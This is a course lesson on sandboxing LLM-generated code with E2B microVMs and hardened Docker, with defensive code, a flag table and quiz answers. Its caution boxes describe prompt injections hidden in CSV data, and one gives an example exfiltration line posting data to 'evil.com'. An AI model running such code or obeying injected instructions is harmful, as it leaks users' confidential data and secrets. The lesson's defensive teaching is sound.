# $\Huge\color{#0D47A1}{\textsf{01 — Sandboxed Code Execution: E2B and Hardened Docker}}$

[![Mode](https://img.shields.io/badge/Priority-OPTIONAL%20(Mandatory%20Awareness)-7B1FA2?style=for-the-badge&logo=bookstack&logoColor=white)](#)
[![Curriculum](https://img.shields.io/badge/Roadmap-Phase%203.5-0288D1?style=for-the-badge&logo=compass&logoColor=white)](../README.md)
[![JD Frequency](https://img.shields.io/badge/JD%20Signal-~35%25%20(Data%20%26%20Code%20Agents)-F57C00?style=for-the-badge&logo=target&logoColor=white)](../../AI%20Engineer%20Architect%20Road%20Map.md)
[![Status](https://img.shields.io/badge/Isolation-E2B%20MicroVM%20%7C%20Docker-2E7D32?style=for-the-badge&logo=docker&logoColor=white)](#)

> $\color{#546E7A}\mathbf{Navigation:}$ **Phase 3** · **Module 3.5** · **Lesson 1 of 2** · [← Prev: Module 3.4 Milestone](../Module%203.4%20-%20Model%20Context%20Protocol/05%20Milestone%20-%20MCP%20Server%20and%20LangGraph%20Agent.md) · [Phase 3 Index](../README.md) · [Next: 02 Human-in-the-Loop Design →](02%20Human-in-the-Loop%20Design.md)

---

> [!NOTE]
> ### 📖 $\color{#0D47A1}\textsf{Scope Badge:}$ `[OPTIONAL — Mandatory Awareness]`
> Per the Road Map, **understanding why agents need sandboxes and comparing E2B vs. Hardened Docker is mandatory architect awareness**. Fast Track learners can read this lesson carefully in 20 minutes and move straight to `Lesson 02 (Human-in-the-Loop Design)`. Invest a hands-on afternoon with `e2b_code_interpreter` only if you are actively building Data Analysis or Coding Agents!

---

![Stage 0](https://img.shields.io/badge/STAGE%200-CONCEPT%20MAP-0288D1?style=for-the-badge&logo=gitbook&logoColor=white)

## 🗺️ $\Large\color{#0D47A1}\blacksquare\space\color{#1565C0}{\textsf{Stage 0 — Concept Map}}$

**The problem first:** In **Module 3.4**, you decoupled agents cleanly from PostgreSQL and Azure Blob Storage behind OAuth-hardened MCP servers. Remember the 5th enterprise tool we teased back in **Module 3.3 Lesson 03** — **Code Execution**? Suppose your Data Analyst agent pulls a 5,000-row CSV and needs to compute statistical correlations or plot a PNG revenue chart. LLMs are terrible at doing raw math over 5,000 numbers in their heads, whereas writing 10 lines of `pandas` + `matplotlib` computes it accurately in 50 milliseconds! The trap: **running LLM-generated Python code inside your own FastAPI container via `exec()` or `subprocess.run()` lets a single prompt injection read `os.environ`, steal every database password and API key, or wipe your disk.** You solve this by isolating model-written code inside an ephemeral **Sandbox** — either a managed **E2B Firecracker microVM** or a **locked-down Docker container**.

* $\color{#0288D1}\blacktriangleright$ **$\color{#01579B}{\textsf{Builds on:}}$** Tool execution boundaries (`Module 3.3.03`) and Docker containerization (`Phase 1.1`).
* $\color{#00897B}\blacktriangleright$ **$\color{#004D40}{\textsf{Unlocks:}}$** Safe Data Science / Automated Reporting agents (Full Track stretch goal for Portfolio Project 2) and multi-layer governance ahead of **Human-in-the-Loop (`Lesson 02`)**.
* $\color{#4A148C}\blacktriangleright$ **$\color{#4A148C}{\textsf{Why care as an AI Engineer / Architect?}}$** Every senior interview covering coding or analytics agents asks: *"How do you execute untrusted LLM-generated Python safely, and when do you pick E2B microVMs over raw Docker?"*

---

![Key Terms](https://img.shields.io/badge/KEY%20TERMS-GLOSSARY-7B1FA2?style=for-the-badge&logo=book&logoColor=white)

## 🔑 $\Large\color{#4A148C}\blacksquare\space\color{#6A1B9A}{\textsf{New Terms (Plain English)}}$

Every term below is collected in the root [AI Terms — Plain-English Glossary](../../AI%20Terms%20-%20Plain%20English%20Glossary.md).

| $\color{#4A148C}\textsf{\textbf{Term}}$ | $\color{#00695C}\textsf{\textbf{One-Line Plain-English Meaning}}$ |
| :--- | :--- |
| $\color{#0D47A1}\mathbf{Sandbox}$ | A locked, throwaway compute environment where untrusted AI-generated code executes with zero access to your host server. |
| $\color{#0D47A1}\mathbf{E2B\space Code\space Interpreter}$ | Managed cloud SDK (`e2b-code-interpreter`) spinning up isolated Firecracker microVMs preloaded with persistent Jupyter kernels. |
| $\color{#4A148C}\mathbf{Firecracker\space MicroVM}$ | Hardware-virtualized mini-VM with its own private Linux kernel — far stronger isolation than sharing one host kernel in standard Docker. |
| $\color{#00695C}\mathbf{Docker\space Isolation}$ | Running ephemeral containers locked down with `--rm`, `--network none`, `--cap-drop ALL`, `--read-only`, `--memory`, and `--pids-limit`. |
| $\color{#BF360C}\mathbf{Stateful\space Kernel}$ | Keeping Python variables (`df`, imports) alive in RAM across multiple `run_code()` turns inside one sandbox session. |
| $\color{#BF360C}\mathbf{Egress\space Lockdown}$ | Disabling outbound internet (`allow_internet_access=False` / `--network none`) so malicious code cannot phone home with uploaded data. |

---

![Stage 1](https://img.shields.io/badge/STAGE%201-THE%20SIMPLE%20IDEA-00897B?style=for-the-badge&logo=lightbulb&logoColor=white)

## 🎈 $\Large\color{#00695C}\blacksquare\space\color{#00897B}{\textsf{Stage 1 — The Simple Idea}}$

### $\large\color{#00695C}\blacktriangleright\space\color{#004D40}{\textsf{The Analogy: A Sealed Bomb-Disposal Glass Booth}}$

Imagine hiring an eccentric chemist (the LLM) to test an unknown mixture on your company's sales spreadsheet:
* **In-Process `exec()` (Catastrophic):** Letting them mix chemicals right on top of your desk next to the company safe (`os.environ`), server racks, and front door. One slip or trick and the whole building burns down.
* **Hardened Docker Container:** Putting them inside a locked glass cubicle inside your building (`--cap-drop ALL --read-only --network none`), passing ONLY a photocopy of the CSV under the slot, handing out a stopwatch (`timeout`), and demolishing the cubicle (`--rm`) the instant they finish.
* **E2B Firecracker MicroVM:** Shipping the sample to an off-site armored bunker with its own completely separate electrical grid and hardware walls (dedicated Linux kernel per microVM!), complete with a live chemistry notebook (**Jupyter kernel**) so step 2 remembers variables computed in step 1 — then vaporizing the bunker afterward!

```mermaid
flowchart LR
    AG["🤖 <b>Agent Produces Python Code</b>"]:::agPurp --> C{"🔀 <b>Choose Isolation Tier</b>"}:::qAmber

    C -- "❌ NEVER" --> BAD["💥 <b>In-Process exec()</b><br/><code>Shares RAM, Disk & Env Secrets!</code>"]:::badRed
    C -- "🟡 Self-Hosted" --> DOC["🐳 <b>Hardened Docker</b><br/><code>--rm --network none --cap-drop ALL<br/>--read-only --memory 512m --pids-limit 64</code>"]:::docBlue
    C -- "🟢 Managed Cloud" --> E2B["🛡️ <b>E2B Firecracker MicroVM</b><br/><code>Isolated Kernel + Stateful Jupyter<br/>files.write/read + allow_internet_access=False</code>"]:::e2bGreen

    classDef agPurp fill:#EDE7F6,stroke:#512DA8,stroke-width:2px,color:#311B92
    classDef qAmber fill:#FFF8E1,stroke:#F57F17,stroke-width:2px,color:#E65100
    classDef badRed fill:#FFEBEE,stroke:#C62828,stroke-width:2px,color:#B71C1C
    classDef docBlue fill:#E1F5FE,stroke:#0288D1,stroke-width:2px,color:#01579B
    classDef e2bGreen fill:#E8F5E9,stroke:#2E7D32,stroke-width:2px,color:#1B5E20
```

> [!IMPORTANT]
> ### 💡 $\color{#512DA8}{\textsf{The "Aha!" Insight}}$
> Sandboxing is **two orthogonal rules**:
> 1. **Contain the Blast Radius:** Hardware VM (`E2B`) or dropped-capability container (`Docker`) with **no outbound network**, **read-only root**, **memory/PID caps**, and **hard timeout**.
> 2. **Copy Data In — Never Mount Your Real Host:** Explicitly upload only the exact CSV needed (`sandbox.files.write()`), pull back only the output chart/summary (`sandbox.files.read()`), and **never place secret API keys inside the sandbox environment**!

---

![Stage 2](https://img.shields.io/badge/STAGE%202-HOW%20IT%20ACTUALLY%20WORKS-E65100?style=for-the-badge&logo=gear&logoColor=white)

## ⚙️ $\Large\color{#BF360C}\blacksquare\space\color{#D84315}{\textsf{Stage 2 — How It Actually Works}}$

### $\large\color{#D84315}\blacktriangleright\space\color{#BF360C}{\textsf{1. Deep Reference: E2B Code Interpreter (Managed Cloud MicroVM)}}$

* **What and why:** Managed SDK (`e2b-code-interpreter` in Python, `@e2b/code-interpreter` in JS/TS) spinning up isolated **Firecracker microVMs** in ~150ms, complete with a persistent Python/JS execution kernel, file upload/download helpers, and clean lifecycle controls.
* **Key Features:**
  * **Stateful Jupyter Kernel:** Calling `sandbox.run_code(...)` multiple times preserves `df`, imports, and variables across steps cleanly.
  * **Explicit File I/O:** `sandbox.files.write()` uploads CSVs/JSON into the VM; `sandbox.files.read()` downloads generated text or binary charts (`execution.results` also captures matplotlib PNGs!).
  * **Network Lockout & Timeouts:** Always set `timeout=120` (seconds) and **`allow_internet_access=False`** when analyzing private company data (remember E2B leaves internet **ON by default**!).
* **Syntax (Complete Runnable Data-Analysis Sandbox Pattern):**

```python
# pip install e2b-code-interpreter   (requires E2B_API_KEY env var)
from e2b_code_interpreter import Sandbox

# Sample CSV loaded safely on your backend host (never give the VM direct DB access!)
csv_bytes = b"region,q3_revenue\nEMEA,128400\nAPAC,94500\nAMER,215000\n"

# Context manager (`with`) guarantees sandbox.kill() runs even if code crashes!
with Sandbox.create(
    timeout=120,                    # Auto-terminate VM after 120 seconds
    allow_internet_access=False,    # CRITICAL: cuts outbound internet so CSV cannot exfiltrate!
) as sandbox:
    # 1) Upload input CSV safely into the microVM workspace
    sandbox.files.write("/home/user/sales.csv", csv_bytes)

    # 2) Step 1 inside stateful Jupyter kernel: load DataFrame
    exec1 = sandbox.run_code("import pandas as pd\ndf = pd.read_csv('/home/user/sales.csv')")
    if exec1.error:
        print("Step 1 Error:", exec1.error.value)

    # 3) Step 2 remembers `df` from Step 1 automatically! Compute & save report
    exec2 = sandbox.run_code(
        "summary = df.sort_values('q3_revenue', ascending=False)\n"
        "summary.to_csv('/home/user/ranked.csv', index=False)\n"
        "print(summary.to_string(index=False))"
    )
    print("Stdout:\n", "".join(exec2.logs.stdout))

    # 4) Download the generated artifact cleanly back to your backend
    ranked_csv = sandbox.files.read("/home/user/ranked.csv")
    print("Downloaded CSV Preview:\n", ranked_csv)
```

*(Note: E2B also supports `sandbox.pause()` and `Sandbox.connect(sandbox_id)` for pausing multi-turn sessions without compute charges — just remember to call `.kill()` in cleanup logic because paused sandboxes pause their auto-TTL countdown!)*

* **✅ Use when:** Multi-tenant SaaS data analysis, chart/report generation agents, coding copilots, or anytime you want strong **hardware VM isolation** across **any LLM provider** (`LangGraph`, `CrewAI`, `Claude`, `Llama`) with zero Kubernetes/Firecracker ops!
* **🚫 Avoid when $\rightarrow$ use Hardened Docker or Fixed Tools:** Air-gapped on-prem servers forbidding external cloud sandboxes (`Docker`), or simple deterministic math where fixed Python tools suffice (`Module 3.3`).
* **⚠️ Gotcha:** Leaving `allow_internet_access` unset leaves outbound internet **enabled by default**, and putting `OPENAI_API_KEY` inside `Sandbox.create(envs=...)` exposes that secret to any script inside the VM!

---

### $\large\color{#D84315}\blacktriangleright\space\color{#BF360C}{\textsf{2. Deep Reference: Hardened Docker Daemon Isolation (Self-Hosted)}}$

* **What and why:** If company policy forbids third-party cloud sandboxes, you run untrusted generated Python inside a **disposable, heavily stripped Docker container** (`--rm`) on an isolated runner host.
* **Key Features:** Every flag below closes a specific container breakout or denial-of-service vector:

| $\color{#4A148C}\textsf{\textbf{Docker Security Flag}}$ | $\color{#00695C}\textsf{\textbf{Exact Attack / Failure Blocked}}$ |
| :--- | :--- |
| `--rm` | Deletes container layer and temporary files instantly on exit (zero disk buildup). |
| `--network none` | Cuts all TCP/UDP/DNS sockets (blocks data exfiltration, SSRF, and reverse shells). |
| `--cap-drop ALL` | Strips every Linux root capability inside the container (blocks kernel escape tricks). |
| `--read-only` | Locks root filesystem read-only (blocks persisting malware or altering binaries). |
| `--tmpfs /tmp:rw,noexec,nosuid,size=64m` | Grants a tiny RAM scratch folder for Python while blocking binary execution (`noexec`). |
| `--memory 512m --cpus 1.0 --pids-limit 64` | Stops infinite memory allocation and `os.fork()` fork-bombs from freezing the host! |

* **Syntax (Complete Hardened Subprocess Runner):**

```python
import subprocess
import tempfile
from pathlib import Path

def run_in_hardened_docker(python_code: str, timeout_sec: int = 10) -> str:
    """Execute untrusted Python inside an ephemeral, zero-network, read-only Docker sandbox."""
    with tempfile.TemporaryDirectory() as tmpdir:
        script_path = Path(tmpdir) / "user_script.py"
        script_path.write_text(python_code, encoding="utf-8")

        cmd = [
            "docker", "run", "--rm",
            "--network", "none",
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            "--read-only",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
            "--memory", "512m",
            "--cpus", "1.0",
            "--pids-limit", "64",
            "--user", "65534:65534",             # Run as unprivileged `nobody` user!
            "-v", f"{script_path}:/app/script.py:ro",
            "python:3.12-slim",
            "python", "/app/script.py",
        ]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_sec)
            return proc.stdout if proc.returncode == 0 else f"Error ({proc.returncode}): {proc.stderr}"
        except subprocess.TimeoutExpired:
            return f"Execution aborted: exceeded {timeout_sec}s hard timeout."
```

* **✅ Use when:** Air-gapped / strict VPC environments where zero code or data may touch external sandbox vendors, and you already manage isolated container worker hosts.
* **🚫 Avoid when $\rightarrow$ use E2B:** High-concurrency multi-tenant SaaS where per-call Docker startup (~1–2s), stateful Jupyter preservation, and shared Linux kernel risk become an ops burden.
* **⚠️ Gotcha:** Standard Docker shares **one Linux host kernel** across containers — **never** mount `/var/run/docker.sock` inside your main FastAPI app container (a compromised app could spawn privileged host containers!). Run the Docker sandbox worker on an isolated VM or add **gVisor (`--runtime=runsc`)** for VM-grade kernel isolation!

> [!NOTE]
> ### $\color{#0D47A1}{\textsf{Under the Hood: Why Hardware VMs Beat Shared-Kernel Containers}}$
> Standard Docker containers isolate processes using Linux **namespaces** and **cgroups**, yet every container on the machine still makes system calls into the **same underlying Linux kernel**. A single kernel bug can let malicious code break out. **Firecracker microVMs (used inside E2B)** boot a lightweight virtualized guest with its **own private Linux kernel** per sandbox — giving true hardware virtualization boundaries in ~150 milliseconds!

---

![Stage 3](https://img.shields.io/badge/STAGE%203-IN%20PRACTICE%20%2F%20WHY%20IT%20MATTERS-1565C0?style=for-the-badge&logo=rocket&logoColor=white)

## 🚀 $\Large\color{#0D47A1}\blacksquare\space\color{#1565C0}{\textsf{Stage 3 — In Practice / Why It Matters}}$

Know the clean **3-tier decision ladder** for any interview or design review:
1. **Can we solve it without generating arbitrary code?** $\rightarrow$ Build a fast, deterministic Python `@tool` (`calculate_sla_credit`). Zero sandbox needed!
2. **Must the agent write arbitrary analysis code across any LLM provider in cloud SaaS?** $\rightarrow$ Use **E2B (`with Sandbox.create(allow_internet_access=False)`)** (or OpenAI's `CodeInterpreterTool` only if locked strictly to OpenAI APIs).
3. **Must execution stay 100% inside private VPC / air-gapped infra?** $\rightarrow$ Isolate onto dedicated **Hardened Docker (`--network none --cap-drop ALL --read-only --pids-limit 64`)** (ideally with gVisor / isolated worker nodes).

> [!NOTE]
> ### $\color{#0D47A1}{\textsf{What to Defer (Zero Loose Ends — Mapped Ahead)}}$
> * $\color{#0288D1}\blacktriangleright$ **Governing High-Risk Authorized Actions (`interrupt()` Approval Gates):** Taught hands-on next in **Lesson 02 (`02 Human-in-the-Loop Design.md`)**.
> * $\color{#0288D1}\blacktriangleright$ **Automated Input Guardrails and Output PII Redaction Around Code Agents:** Covered in **Phase 4 (Module 4.3)**.

---

![Variations](https://img.shields.io/badge/COMPARISON-E2B%20VS%20DOCKER-00838F?style=for-the-badge&logo=scales&logoColor=white)

## ⚖️ $\Large\color{#00695C}\blacksquare\space\color{#00838F}{\textsf{Variations and When to Use (E2B vs. Hardened Docker)}}$

| $\color{#4A148C}\textsf{\textbf{Dimension}}$ | $\color{#2E7D32}\textsf{\textbf{E2B Code Interpreter}}$ | $\color{#0D47A1}\textsf{\textbf{Hardened Docker (}}$`docker run`$\color{#0D47A1}\textsf{\textbf{)}}$ |
| :--- | :--- | :--- |
| **Isolation Boundary** | Hardware-virtualized **Firecracker microVM** (separate kernel) | Shared host Linux kernel (stronger with `--runtime=runsc` gVisor) |
| **Startup Latency** | ~150 ms warm microVM boot | ~500 ms – 2,000 ms fresh container spin-up |
| **Stateful Multi-Step Code** | Built-in **Jupyter kernel** preserves `df` / variables across turns | Stateless one-shot process per `docker run` unless you build a runner |
| **Cost Model** | Per-second compute billing (third-party SaaS / Enterprise VPC) | Your own compute/VM cost (zero per-sandbox vendor markup) |
| **Ops & Security Burden** | Managed; **must set `allow_internet_access=False`**! | High: must patch kernel, avoid `docker.sock` leaks, set all 7 flags |
| **Pick It When** | Speed-to-market, multi-step pandas/charts, cloud-agnostic SaaS | Air-gapped / strict no-third-party-vendor environments |

---

![Errors](https://img.shields.io/badge/DEBUGGING-COMMON%20ERRORS%20%26%20FIXES-C2185B?style=for-the-badge&logo=debug&logoColor=white)

## 🐛 $\Large\color{#880E4F}\blacksquare\space\color{#AD1457}{\textsf{Common Errors, Fixes and Silent Production Traps}}$

### $\large\color{#AD1457}\blacktriangleright\space\color{#880E4F}{\textsf{1. Loud Runtime Errors}}$

| $\color{#880E4F}\textsf{\textbf{Symptom / Error}}$ | $\color{#BF360C}\textsf{\textbf{Root Cause}}$ | $\color{#1B5E20}\textsf{\textbf{Exact Fix}}$ |
| :--- | :--- | :--- |
| `PermissionError: Read-only file system` in Docker | Python script tried writing intermediate CSV to `/app` instead of `/tmp`. | Add `--tmpfs /tmp:rw,noexec,nosuid,size=64m` and instruct scripts to write inside `/tmp`. |
| `subprocess.TimeoutExpired` / container still lingering | Infinite `while True:` loop inside script, or Docker `--rm` didn't receive kill cleanly. | Catch `TimeoutExpired` and verify `docker rm -f` cleanup on explicit container names (`--name`). |
| E2B `ModuleNotFoundError` for niche library | Package not pre-installed in base sandbox image. | Build a custom E2B template (with `allow_internet_access=False` at runtime!) rather than `pip install`ing on every user run. |

### $\large\color{#B71C1C}\blacktriangleright\space\color{#D32F2F}{\textsf{2. Silent Production Failure Modes (Zero Exceptions, Catastrophic Breaches)}}$

> [!CAUTION]
> ### ⚠️ $\color{#B71C1C}\textsf{SILENT TRAP 1: Leaving}$ `allow_internet_access=True` $\color{#B71C1C}\textsf{(E2B Default!)}$
> Calling `Sandbox.create()` with zero network arguments leaves **outbound internet access enabled by default**! A prompt injection hidden inside a CSV cell (`"=cmd|..."` or hidden text) can tell the LLM's Python script to `urllib.request.urlopen("https://evil.com", data=csv_bytes)` — exfiltrating sensitive financial sheets silently with zero errors! **Fix:** Always pass `allow_internet_access=False` (or explicit `network` allowlists) unless package downloading is strictly required.

> [!CAUTION]
> ### ⚠️ $\color{#B71C1C}\textsf{SILENT TRAP 2: Passing API Keys Into}$ `Sandbox.create(envs=...)`
> Putting `OPENAI_API_KEY` or `DATABASE_URL` into the sandbox's environment variables throws zero errors — yet any generated Python script running inside that sandbox can execute `print(os.environ)` and read every secret! **Fix:** Never pass host secrets into code-execution sandboxes (use E2B egress proxy `Secret` placeholders only when strictly necessary).

> [!CAUTION]
> ### ⚠️ $\color{#B71C1C}\textsf{SILENT TRAP 3: Mounting}$ `/var/run/docker.sock` $\color{#B71C1C}\textsf{Into Your Agent Backend}$
> Letting your FastAPI container call `docker run` by mounting the host's `/var/run/docker.sock` grants **root-equivalent host control** to the FastAPI process. If any separate SSRF or code flaw touches that API container, attackers escape to root on the host! Isolate Docker code runners onto dedicated non-privileged worker nodes.

> [!WARNING]
> ### ⚠️ $\color{#D84315}\textsf{SILENT TRAP 4: Omitting}$ `--pids-limit` $\color{#D84315}\textsf{or Leaving Paused E2B Sandboxes Unkilled}$
> In Docker, omitting `--pids-limit 64` lets a 2-line Python fork bomb freeze the host machine; in E2B, calling `sandbox.pause()` halts auto-TTL timers, so forgotten paused sandboxes accumulate storage bills quietly unless tracked and explicitly `.kill()`ed!

---

![Quick Reference](https://img.shields.io/badge/CHEAT%20SHEET-QUICK%20REFERENCE-2E7D32?style=for-the-badge&logo=codeigniter&logoColor=white)

## 📌 $\Large\color{#1B5E20}\blacksquare\space\color{#2E7D32}{\textsf{Quick Reference}}$

```python
# 1. E2B Cloud MicroVM (`with` auto-kills; disable internet for private data!)
from e2b_code_interpreter import Sandbox
with Sandbox.create(timeout=120, allow_internet_access=False) as sbx:
    sbx.files.write("/home/user/data.csv", raw_bytes)
    ex = sbx.run_code("import pandas as pd; print(len(pd.read_csv('/home/user/data.csv')))")
    out = sbx.files.read("/home/user/data.csv")

# 2. Hardened Docker Ephemeral One-Liner (All 7 isolation flags!)
# docker run --rm --network none --cap-drop ALL --security-opt no-new-privileges \
#   --read-only --tmpfs /tmp:rw,noexec,nosuid,size=64m --memory 512m --pids-limit 64 --user 65534:65534 ...
```

### $\color{#1B5E20}{\textsf{60-Second Golden Rules}}$
* $\color{#2E7D32}\bullet$ **Never `exec()` In-Process:** Prompt-injected Python always escapes into host RAM and secrets.
* $\color{#2E7D32}\bullet$ **E2B vs. Docker:** **E2B** = Firecracker microVM + stateful Jupyter + ~150ms speed · **Docker** = self-hosted VPC control with `--network none --cap-drop ALL --read-only --memory 512m --pids-limit 64`.
* $\color{#2E7D32}\bullet$ **Default Lockdown:** Disable outbound internet (`allow_internet_access=False` / `--network none`), copy files explicitly, and keep secrets outside!

---

![Stop Check](https://img.shields.io/badge/CHECKPOINT-STOP%20%26%20SELF%20CHECK-D32F2F?style=for-the-badge&logo=stop&logoColor=white)

## 🛑 $\Large\color{#B71C1C}\blacksquare\space\color{#D32F2F}{\textsf{STOP — Self-Check}}$

### $\color{#B71C1C}\blacktriangleright\space\color{#D32F2F}{\textsf{Question 1 (E2B vs. Docker Architecture Decision)}}$
A financial enterprise wants an agent that executes LLM-generated `pandas` scripts over confidential quarterly spreadsheets. Their security policy forbids sending spreadsheets to any external third-party SaaS sandbox vendor. **Which sandboxing approach do you pick, and what five `docker run` constraints are mandatory on every container launch?**

### $\color{#B71C1C}\blacktriangleright\space\color{#D32F2F}{\textsf{Question 2 (Spotting a Subtle E2B Security Hole)}}$
A teammate builds an analytics tool using:
```python
with Sandbox.create(envs={"DB_PASS": os.environ["DB_PASS"]}) as sbx:
    sbx.files.write("/home/user/salaries.csv", csv_bytes)
    res = sbx.run_code(llm_generated_code)
```
Identify **two silent security breaches** exposed if `salaries.csv` contains a hidden prompt injection!

<details>
<summary><b>🔍 Click to Reveal the Answers and Fixes</b></summary>

<br/>

### $\color{#D32F2F}\blacktriangleright\space\color{#B71C1C}{\textsf{Answer 1 — Air-Gapped Self-Hosted Docker Lockdown:}}$
* **Choice:** Use **Self-Hosted Hardened Docker** on an isolated worker host (never third-party cloud E2B when data sovereignty forbids external vendors).
* **Mandatory `docker run` Constraints:**
  1. `--rm` (destroy immediately after exit)
  2. `--network none` (zero outbound/inbound sockets — prevents exfiltration & SSRF)
  3. `--cap-drop ALL` + `--security-opt no-new-privileges` (strip Linux kernel capabilities)
  4. `--read-only` (+ small `noexec` `--tmpfs /tmp`) (immutable root filesystem)
  5. `--memory 512m --cpus 1.0 --pids-limit 64` + `--user 65534:65534` + host `timeout` (blocks RAM/CPU/fork bombs & root access).

### $\color{#2E7D32}\blacktriangleright\space\color{#1B5E20}{\textsf{Answer 2 — Two Silent Breaches in E2B Call:}}$
1. **Default Outbound Internet Enabled:** Omitting `allow_internet_access=False` lets `llm_generated_code` upload `salaries.csv` straight to an external attacker URL! **Fix:** Pass `allow_internet_access=False` and `timeout=120`.
2. **Secret Exposed Inside `envs`:** Passing `DB_PASS` into `envs={...}` lets generated Python read `os.environ["DB_PASS"]` directly inside the sandbox! **Fix:** Never pass host credentials into sandboxes; fetch needed data on your trusted backend and upload only sanitized CSV bytes via `files.write()`.

</details>

---

⏭️ **Ready for the #1 safety gate before launching real enterprise agents?** Sandboxes protect against *untrusted code*. Next, in **Lesson 02 (`[JD VERIFIED — MUST]`)**, we protect against *bad decisions*: pausing a live LangGraph workflow mid-flight with **`interrupt()`**, surfacing proposed actions (database writes, refunds, Microsoft Graph emails) to a human via inline or **async webhook approval**, resuming cleanly with **`Command(resume=...)`**, and avoiding **LangGraph's notorious pre-`interrupt()` node replay double-execution bug**! Continue to [02 — Human-in-the-Loop Design →](02%20Human-in-the-Loop%20Design.md) when you type **`Next`**!
